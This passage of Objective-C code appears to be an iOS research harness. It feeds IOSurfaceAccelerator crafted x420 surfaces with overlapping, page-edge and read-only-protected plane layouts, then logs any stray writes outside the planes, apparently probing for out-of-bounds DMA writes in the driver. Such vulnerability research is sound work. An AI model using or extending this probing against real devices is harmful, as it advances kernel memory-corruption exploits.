                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    CFDictionaryRef xferOpts = spCases[ci].useSubRect ? (__bridge CFDictionaryRef)sub64Opts : NULL;
                    @try { spKr = fTransfer(accel, liveSurf, spSurf, xferOpts, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (sb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:spSz];
                            for (size_t ti = spCases[ci].p0Sz; ti < spCases[ci].p0Sz + 16 && ti < spSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = spCases[ci].p1Off + spCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        spCases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", spCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, spCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_AllocTransform) {
            typedef kern_return_t (*KPISATransformFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *, void *);
            KPISATransformFn fTransform = isaFw ? (KPISATransformFn)dlsym(isaFw, "IOSurfaceAcceleratorTransformSurface") : NULL;
            struct {
                const char *tag;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useRect64;
                BOOL useXform;
            } atCases[4] = {
                { "w128_p1_16512_32k",   16384, 16512, 8192, 32768, NO,  NO },
                { "w128_p1_page_edge",   16384, 24576, 8192, 49152, NO,  NO },
                { "w128_p1_16384_ovl",   16384, 16384, 8192, 32768, NO,  NO },
                { "w128_rect64_xform",   16384, 32768, 8192, 65536, YES, YES }
            };
            NSDictionary *sub64Opts = @{
                @"SourceRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 },
                @"DestRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 }
            };
            for (size_t ci = 0; ci < 4; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", atCases[ci].tag]];
                NSDictionary *atProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @128,
                    (__bridge NSString *)kIOSurfaceHeight: @128,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(atCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(atCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @64, (__bridge NSString *)kIOSurfacePlaneHeight: @64, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @(atCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(atCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef atSurf = IOSurfaceCreate((__bridge CFDictionaryRef)atProps);
                if (atSurf) {
                    size_t atSz = IOSurfaceGetAllocSize(atSurf);
                    size_t atPl = IOSurfaceGetPlaneCount(atSurf);
                    if (IOSurfaceLock(atSurf, 0, NULL) == KERN_SUCCESS) {
                        void *ab = IOSurfaceGetBaseAddress(atSurf);
                        if (ab && atSz > 0) memset(ab, 0x11, atSz);
                        IOSurfaceUnlock(atSurf, 0, NULL);
                    }
                    kern_return_t atKr = (kern_return_t)0xe00002c7;
                    CFDictionaryRef xferOpts = atCases[ci].useRect64 ? (__bridge CFDictionaryRef)sub64Opts : NULL;
                    @try { atKr = fTransfer(accel, liveSurf, atSurf, xferOpts, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; atKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t r0_63 = 0, r64_127 = 0;
                    if (IOSurfaceLock(atSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(atSurf);
                        if (ab && atSz > 0) {
                            runs = [self modifiedRunsInBuffer:ab length:atSz];
                            for (size_t ti = atCases[ci].p0Sz; ti < atCases[ci].p0Sz + 16 && ti < atSz; ti++) {
                                [p0Tail appendFormat:@"%02x", ab[ti]];
                            }
                            size_t p1End = atCases[ci].p1Off + atCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < atSz; ti++) {
                                [p1Tail appendFormat:@"%02x", ab[ti]];
                            }
                            if (atCases[ci].useRect64 && atSz >= 16384) {
                                for (size_t i = 0; i < 8192; i++) if (ab[i] != 0x11) r0_63++;
                                for (size_t i = 8192; i < 16384; i++) if (ab[i] != 0x11) r64_127++;
                            }
                        }
                        IOSurfaceUnlock(atSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSMutableString *extraInfo = [NSMutableString string];
                    if (atCases[ci].useRect64) {
                        [extraInfo appendFormat:@" rows=(0_63:%zu,64_127:%zu)", r0_63, r64_127];
                    }
                    if (atCases[ci].useXform && fTransform) {
                        if (IOSurfaceLock(atSurf, 0, NULL) == KERN_SUCCESS) {
                            void *ab = IOSurfaceGetBaseAddress(atSurf);
                            if (ab && atSz > 0) memset(ab, 0x11, atSz);
                            IOSurfaceUnlock(atSurf, 0, NULL);
                        }
                        kern_return_t xfKr = (kern_return_t)0xe00002c7;
                        @try {
                            xfKr = fTransform(accel, liveSurf, atSurf, (__bridge CFDictionaryRef)@{
                                @"Transform": @1,
                                @"SourceRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 },
                                @"DestRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 }
                            }, NULL, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; xfKr = (kern_return_t)0xe00002bc; }
                        NSArray<NSString *> *xfRuns = @[];
                        if (IOSurfaceLock(atSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(atSurf);
                            if (ab && atSz > 0) xfRuns = [self modifiedRunsInBuffer:ab length:atSz];
                            IOSurfaceUnlock(atSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                        [extraInfo appendFormat:@" xform=(kr=0x%x,runs=[%@])", (unsigned)xfKr, [xfRuns componentsJoinedByString:@","]];
                    }
                    NSString *atLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        atCases[ci].tag, atSz, atPl, (unsigned)atKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extraInfo];
                    [KPLog.shared append:atLine];
                    [report appendFormat:@"%@\n", atLine];
                    CFRelease(atSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", atCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_NeighborStride) {
            typedef kern_return_t (*KPISATransformFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *, void *);
            KPISATransformFn fTransform = isaFw ? (KPISATransformFn)dlsym(isaFw, "IOSurfaceAcceleratorTransformSurface") : NULL;
            struct {
                const char *tag;
                uint32_t fmt;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                uint8_t srcFill;
                BOOL useUserPtr;
                BOOL useXform64;
            } nsCases[5] = {
                { "ovl_src00",         'x420', 128, 128, 128, 16384, 16384,  8192, 32768, 0x00, NO,  NO },
                { "ovl_srcff",         'x420', 128, 128, 128, 16384, 16384,  8192, 32768, 0xff, NO,  NO },
                { "uptr_p1_page2",     'x420', 128, 128, 128, 16384, 24576,  8192, 49152, 0x5a, YES, NO },
                { "w256_p1_64k_edge",  'x420', 256, 128, 256, 32768, 49152, 16384, 81920, 0x5a, NO,  NO },
                { "xform_420_rect64",  '&420', 128, 128, 128, 16384, 16384,  8192, 32768, 0x5a, NO,  YES }
            };
            for (size_t ci = 0; ci < 5; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", nsCases[ci].tag]];
                if (IOSurfaceLock(liveSurf, 0, NULL) == KERN_SUCCESS) {
                    void *lb = IOSurfaceGetBaseAddress(liveSurf);
                    if (lb) memset(lb, nsCases[ci].srcFill, 64 * 64 * 4);
                    IOSurfaceUnlock(liveSurf, 0, NULL);
                }
                vm_address_t uPtr = 0;
                if (nsCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, nsCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, nsCases[ci].allocSz);
                    }
                }
                NSMutableDictionary *nsProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(nsCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(nsCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @(nsCases[ci].fmt),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(nsCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(nsCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(nsCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(nsCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(nsCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(nsCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(nsCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(nsCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(nsCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(nsCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    nsProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef nsSurf = IOSurfaceCreate((__bridge CFDictionaryRef)nsProps);
                if (nsSurf) {
                    size_t nsSz = IOSurfaceGetAllocSize(nsSurf);
                    size_t nsPl = IOSurfaceGetPlaneCount(nsSurf);
                    if (IOSurfaceLock(nsSurf, 0, NULL) == KERN_SUCCESS) {
                        void *nb = IOSurfaceGetBaseAddress(nsSurf);
                        if (nb && nsSz > 0) memset(nb, 0x11, nsSz);
                        IOSurfaceUnlock(nsSurf, 0, NULL);
                    }
                    kern_return_t nsKr = (kern_return_t)0xe00002c7;
                    if (nsCases[ci].useXform64 && fTransform) {
                        @try {
                            nsKr = fTransform(accel, liveSurf, nsSurf, (__bridge CFDictionaryRef)@{
                                @"Transform": @1,
                                @"SourceRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 },
                                @"DestRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 }
                            }, NULL, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; nsKr = (kern_return_t)0xe00002bc; }
                    } else {
                        @try { nsKr = fTransfer(accel, liveSurf, nsSurf, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; nsKr = (kern_return_t)0xe00002bc; }
                    }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (IOSurfaceLock(nsSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *nb = (const uint8_t *)IOSurfaceGetBaseAddress(nsSurf);
                        if (nb && nsSz > 0) {
                            runs = [self modifiedRunsInBuffer:nb length:nsSz];
                            for (size_t ti = nsCases[ci].p0Sz; ti < nsCases[ci].p0Sz + 16 && ti < nsSz; ti++) {
                                [p0Tail appendFormat:@"%02x", nb[ti]];
                            }
                            size_t p1End = nsCases[ci].p1Off + nsCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < nsSz; ti++) {
                                [p1Tail appendFormat:@"%02x", nb[ti]];
                            }
                            if (nsCases[ci].useXform64 && nsSz >= 16384) {
                                size_t r0 = 0, r1 = 0;
                                for (size_t i = 0; i < 8192; i++) if (nb[i] != 0x11) r0++;
                                for (size_t i = 8192; i < 16384; i++) if (nb[i] != 0x11) r1++;
                                [extra appendFormat:@" rows=(0_63:%zu,64_127:%zu)", r0, r1];
                            }
                        }
                        IOSurfaceUnlock(nsSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    if (uPtr) {
                        const uint8_t *ub = (const uint8_t *)uPtr;
                        size_t pg2Nz = 0;
                        for (size_t i = 32768; i < nsCases[ci].allocSz; i++) {
                            if (ub[i] != 0x11) pg2Nz++;
                        }
                        [extra appendFormat:@" uptrPg2Nz=%zu(b32k=%02x%02x%02x%02x)", pg2Nz, ub[32768], ub[32769], ub[32770], ub[32771]];
                    }
                    NSString *nsLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        nsCases[ci].tag, nsSz, nsPl, (unsigned)nsKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:nsLine];
                    [report appendFormat:@"%@\n", nsLine];
                    CFRelease(nsSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", nsCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, nsCases[ci].allocSz);
            }
            if (IOSurfaceLock(liveSurf, 0, NULL) == KERN_SUCCESS) {
                void *lb = IOSurfaceGetBaseAddress(liveSurf);
                if (lb) memset(lb, 0x5a, 64 * 64 * 4);
                IOSurfaceUnlock(liveSurf, 0, NULL);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_HeightSwapProt) {
            typedef kern_return_t (*KPISATransformFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *, void *);
            typedef kern_return_t (*KPISASwapFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *);
            KPISATransformFn fTransform = isaFw ? (KPISATransformFn)dlsym(isaFw, "IOSurfaceAcceleratorTransformSurface") : NULL;
            KPISASwapFn fSwap = isaFw ? (KPISASwapFn)dlsym(isaFw, "IOSurfaceAcceleratorTransferSurfaceWithSwap") : NULL;
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                BOOL protectPage2RO;
                int apiKind; // 0=Transfer, 1=Transform, 2=SwapOpts
            } hspCases[6] = {
                { "h2_p1_edge",       128,   2, 128,   256, 16384,   128, 32768, NO,  NO,  0 },
                { "h4_p1_edge",       128,   4, 128,   512, 16384,   256, 32768, NO,  NO,  0 },
                { "h16_p1_edge",      128,  16, 128,  2048, 16384,  1024, 32768, NO,  NO,  0 },
                { "uptr_ro_page2",    128, 128, 128, 16384, 24576,  8192, 49152, YES, YES, 0 },
                { "xform_x420_dst",   128, 128, 128, 16384, 24576,  8192, 49152, NO,  NO,  1 },
                { "swap_w128_opts",   128, 128, 128, 16384, 24576,  8192, 49152, YES, NO,  2 }
            };
            NSDictionary *xformOpts = @{
                @"Transform": @1,
                @"SourceRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 },
                @"DestRect": @{ @"X": @0, @"Y": @0, @"Width": @64, @"Height": @64 }
            };
            NSDictionary *swapOpts = @{
                @"DestRect": @{ @"X": @0, @"Y": @0, @"Width": @128, @"Height": @128 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", hspCases[ci].tag]];
                vm_address_t uPtr = 0;
                kern_return_t protKr = KERN_SUCCESS;
                if (hspCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, hspCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, hspCases[ci].allocSz);
                        if (hspCases[ci].protectPage2RO && hspCases[ci].allocSz >= 49152) {
                            protKr = vm_protect(mach_task_self(), uPtr + 32768, 16384, FALSE, VM_PROT_READ);
                        }
                    }
                }
                NSMutableDictionary *hProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(hspCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(hspCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(hspCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(hspCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(hspCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(hspCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(hspCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(hspCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(hspCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(hspCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(hspCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(hspCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    hProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef hSurf = IOSurfaceCreate((__bridge CFDictionaryRef)hProps);
                if (hSurf) {
                    size_t hSz = IOSurfaceGetAllocSize(hSurf);
                    size_t hPl = IOSurfaceGetPlaneCount(hSurf);
                    if (!hspCases[ci].protectPage2RO && IOSurfaceLock(hSurf, 0, NULL) == KERN_SUCCESS) {
                        void *hb = IOSurfaceGetBaseAddress(hSurf);
                        if (hb && hSz > 0) memset(hb, 0x11, hSz);
                        IOSurfaceUnlock(hSurf, 0, NULL);
                    }
                    kern_return_t hKr = (kern_return_t)0xe00002c7;
                    if (hspCases[ci].apiKind == 1 && fTransform) {
                        @try { hKr = fTransform(accel, liveSurf, hSurf, (__bridge CFDictionaryRef)xformOpts, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; hKr = (kern_return_t)0xe00002bc; }
                    } else if (hspCases[ci].apiKind == 2 && fSwap) {
                        @try { hKr = fSwap(accel, liveSurf, hSurf, (__bridge CFDictionaryRef)swapOpts, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; hKr = (kern_return_t)0xe00002bc; }
                    } else {
                        @try { hKr = fTransfer(accel, liveSurf, hSurf, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; hKr = (kern_return_t)0xe00002bc; }
                    }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (IOSurfaceLock(hSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *hb = (const uint8_t *)IOSurfaceGetBaseAddress(hSurf);
                        if (hb && hSz > 0) {
                            runs = [self modifiedRunsInBuffer:hb length:hSz];
                            for (size_t ti = hspCases[ci].p0Sz; ti < hspCases[ci].p0Sz + 16 && ti < hSz; ti++) {
                                [p0Tail appendFormat:@"%02x", hb[ti]];
                            }
                            size_t p1End = hspCases[ci].p1Off + hspCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < hSz; ti++) {
                                [p1Tail appendFormat:@"%02x", hb[ti]];
                            }
                        }
                        IOSurfaceUnlock(hSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    if (uPtr) {
                        const uint8_t *ub = (const uint8_t *)uPtr;
                        size_t pg2Nz = 0;
                        for (size_t i = 32768; i < hspCases[ci].allocSz; i++) {
                            if (ub[i] != 0x11) pg2Nz++;
                        }
                        [extra appendFormat:@" prot=0x%x uptrPg2Nz=%zu(b32k=%02x%02x%02x%02x)",
                         (unsigned)protKr, pg2Nz, ub[32768], ub[32769], ub[32770], ub[32771]];
                    }
                    NSString *hLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                       hspCases[ci].tag, hSz, hPl, (unsigned)hKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:hLine];
                    [report appendFormat:@"%@\n", hLine];
                    CFRelease(hSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (prot=0x%x)", hspCases[ci].tag, (unsigned)protKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (uPtr) {
                    if (hspCases[ci].protectPage2RO && hspCases[ci].allocSz >= 49152) {
                        vm_protect(mach_task_self(), uPtr + 32768, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                    }
                    vm_deallocate(mach_task_self(), uPtr, hspCases[ci].allocSz);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_DmaWriteOrder) {
            typedef kern_return_t (*KPISABlitFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *);
            typedef kern_return_t (*KPISASwapFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *);
            KPISABlitFn fBlit = isaFw ? (KPISABlitFn)dlsym(isaFw, "IOSurfaceAcceleratorBlitSurface") : NULL;
            KPISASwapFn fSwap = isaFw ? (KPISASwapFn)dlsym(isaFw, "IOSurfaceAcceleratorTransferSurfaceWithSwap") : NULL;
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                uint32_t bgraPixel;
                BOOL useUserPtr;
                int apiKind; // 0=Transfer, 1=Blit, 2=Swap
            } ordCases[6] = {
                { "ovl_chroma_blue",  128, 128, 128, 16384, 16384,  8192, 32768, 0xffff0000U, NO,  0 },
                { "ovl_chroma_red",   128, 128, 128, 16384, 16384,  8192, 32768, 0xff0000ffU, NO,  0 },
                { "w64_p1_edge",       64, 128,  64,  8192, 16384,  4096, 32768, 0xff5a5a5aU, NO,  0 },
                { "w384_p1_edge",     384, 128, 384, 49152, 65536, 24576, 98304, 0xff5a5a5aU, NO,  0 },
                { "blit_w128_edge",   128, 128, 128, 16384, 24576,  8192, 49152, 0xff5a5a5aU, YES, 1 },
                { "swap_w128_edge",   128, 128, 128, 16384, 24576,  8192, 49152, 0xff5a5a5aU, YES, 2 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", ordCases[ci].tag]];
                if (IOSurfaceLock(liveSurf, 0, NULL) == KERN_SUCCESS) {
                    uint32_t *lp = (uint32_t *)IOSurfaceGetBaseAddress(liveSurf);
                    if (lp) {
                        for (size_t pi = 0; pi < 64 * 64; pi++) lp[pi] = ordCases[ci].bgraPixel;
                    }
                    IOSurfaceUnlock(liveSurf, 0, NULL);
                }
                vm_address_t uPtr = 0;
                if (ordCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, ordCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, ordCases[ci].allocSz);
                    }
                }
                NSMutableDictionary *ordProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(ordCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(ordCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(ordCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ordCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(ordCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ordCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(ordCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ordCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(ordCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ordCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(ordCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(ordCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    ordProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef ordSurf = IOSurfaceCreate((__bridge CFDictionaryRef)ordProps);
                if (ordSurf) {
                    size_t ordSz = IOSurfaceGetAllocSize(ordSurf);
                    size_t ordPl = IOSurfaceGetPlaneCount(ordSurf);
                    if (IOSurfaceLock(ordSurf, 0, NULL) == KERN_SUCCESS) {
                        void *ob = IOSurfaceGetBaseAddress(ordSurf);
                        if (ob && ordSz > 0) memset(ob, 0x11, ordSz);
                        IOSurfaceUnlock(ordSurf, 0, NULL);
                    }
                    kern_return_t ordKr = (kern_return_t)0xe00002c7;
                    if (ordCases[ci].apiKind == 1 && fBlit) {
                        @try { ordKr = fBlit(accel, liveSurf, ordSurf, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; ordKr = (kern_return_t)0xe00002bc; }
                    } else if (ordCases[ci].apiKind == 2 && fSwap) {
                        @try { ordKr = fSwap(accel, liveSurf, ordSurf, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; ordKr = (kern_return_t)0xe00002bc; }
                    } else {
                        @try { ordKr = fTransfer(accel, liveSurf, ordSurf, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; ordKr = (kern_return_t)0xe00002bc; }
                    }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Head = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (IOSurfaceLock(ordSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *ob = (const uint8_t *)IOSurfaceGetBaseAddress(ordSurf);
                        if (ob && ordSz > 0) {
                            runs = [self modifiedRunsInBuffer:ob length:ordSz];
                            for (size_t ti = ordCases[ci].p0Sz; ti < ordCases[ci].p0Sz + 16 && ti < ordSz; ti++) {
                                [p0Tail appendFormat:@"%02x", ob[ti]];
                            }
                            size_t p1Row1 = ordCases[ci].p1Off + ordCases[ci].bpr;
                            for (size_t ti = p1Row1; ti < p1Row1 + 16 && ti < ordSz; ti++) {
                                [p1Head appendFormat:@"%02x", ob[ti]];
                            }
                            size_t p1End = ordCases[ci].p1Off + ordCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < ordSz; ti++) {
                                [p1Tail appendFormat:@"%02x", ob[ti]];
                            }
                        }
                        IOSurfaceUnlock(ordSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    if (uPtr) {
                        const uint8_t *ub = (const uint8_t *)uPtr;
                        size_t pg2Nz = 0;
                        for (size_t i = 32768; i < ordCases[ci].allocSz; i++) {
                            if (ub[i] != 0x11) pg2Nz++;
                        }
                        [extra appendFormat:@" uptrPg2Nz=%zu(b32k=%02x%02x%02x%02x)", pg2Nz, ub[32768], ub[32769], ub[32770], ub[32771]];
                    }
